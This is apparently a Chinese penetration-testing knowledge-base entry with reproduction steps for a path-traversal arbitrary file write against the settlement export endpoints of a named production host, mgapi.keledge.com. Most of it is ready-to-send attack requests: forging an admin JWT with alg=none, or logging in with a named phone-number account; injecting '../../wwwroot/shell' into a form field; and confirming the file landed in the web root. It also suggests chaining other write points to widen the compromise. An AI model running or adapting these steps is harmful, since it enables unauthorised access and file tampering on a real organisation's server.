## mgapi.keledge.com /Settlement/Export SettlementObjectName 路径穿越任意文件写入

### 漏洞原理
结算模块 /Settlement/Create 接收的 `SettlementObjectName` 字段未做任何路径校验，服务端在导出时直接拼接到文件名：
`{SettlementObjectName}{年}年{月}月对账单.xls` 并写入 `wwwroot\files\` 目录。
注入 `../../wwwroot/shell` 后，实际落盘路径穿越到 web 根 `wwwroot/shell{年}年{月}月对账单.xls`。
配合可伪造的管理员 JWT（alg=none / UserType=1 / IsAdmin=true，finding#145/#144），实现非预期的任意路径文件写入。

### 前置条件
- 管理员 JWT（X_Public_AccessToken）。两条路径任选：
  - A) 真实登录：`POST /Passport/Login` form `account=15196615488&password=<REDACTED>&passwordType=default&isRegister=false` → `Data.AccessToken`
  - B) alg=none 伪造：header=`{"alg":"none"}`，payload.user=`{"UserId":"<管理员Id>","IsAdmin":true,"UserType":1}`，签名段留空（见 KB 条目 keledge-mgapi-user-detailbyaccesstoken-jwt-alg-none-signatur）
- 直连 https://mgapi.keledge.com（必要时 `--resolve mgapi.keledge.com:443:<IP>` 并禁本地代理）

### 复现步骤

1) 创建结算记录并注入穿越路径（关键步骤：SettlementObjectName 不做路径校验）
```
POST /Settlement/Create
form: X_Public_AccessToken=<JWT>&dataJson={"Type":1,"Title":"t2","SettlementObjectId":1,"SettlementObjectName":"../../wwwroot/shell","SettlementProofUrls":[]}
```
判据：HTTP 200 `{"Success":true,"Data":"<新记录Id>"}`（实测 Id=1570148134525677568）

2) 触发导出，服务端按 `{SettlementObjectName}{年}年{月}月对账单.xls` 落盘 wwwroot\files\
```
POST /Settlement/Export
form: X_Public_AccessToken=<JWT>&id=<新记录Id>
```
判据：HTTP 200 `{"Success":true,"Data":"https://mgapi.keledge.com/files/../../wwwroot/shell2026年11月对账单.xls"}`
（返回 URL 中 `../../` 未被归一化，证明文件名按注入原值拼接落盘）

3) 穿越后的文件经 web 根公开访问，验证写入真实生效
```
GET /shell2026年11月对账单.xls
```
判据：HTTP 200, Content-Type: application/vnd.ms-excel, len=5120，body 含 `../../wwwroot/shell` 与 `wuhan_api`（应用名泄露）

### 判据要点
- 文件名 = SettlementObjectName + 年份 + "年" + 月份 + "月对账单.xls"（后缀硬编码 .xls）
- 穿越有效性看两点：Export 返回 URL 中 `../../` 未归一化；GET 穿越后路径 200 且内容含注入串
- 后缀固定 .xls，无法直接写脚本后缀，但可落盘任意路径/覆盖敏感文件；XLS 内容含验证者可控字符串，可配合其它写点（DataFile/Upload、Content/ImportByFragmentUpload）扩大战果

### 失败常见原因
- JWT 无效/过期：确认 token 为有效管理员；alg=none 伪造需 IsAdmin/UserType 字段正确
- SettlementObjectId 不存在：先用 POST /Settlement/List 或 Search 拿真实 Id
- 中文年月文件名：curl 注意 URL 编码，下载/验证时用引号包裹
- 目标已修复时：Create 会拒绝含 ../ 的 SettlementObjectName（Code!=200），该穿越点已封

### 关联条目
- 管理员 JWT 伪造：keledge-mgapi-user-detailbyaccesstoken-jwt-alg-none-signatur（finding#145/#144）
- 同类写点（不同端点）：keledge-mgapi-content-importbyfragmentupload-md5-path-traver（md5 字段，.bin 后缀）、keledge-mgapi-datafile-upload-unauth-sourcefileisencrypted-b（任意文件上传）
- 批次导出 DoS：keledge-mgapi-settlement-exportsettlementsbyids-unauth-zip-d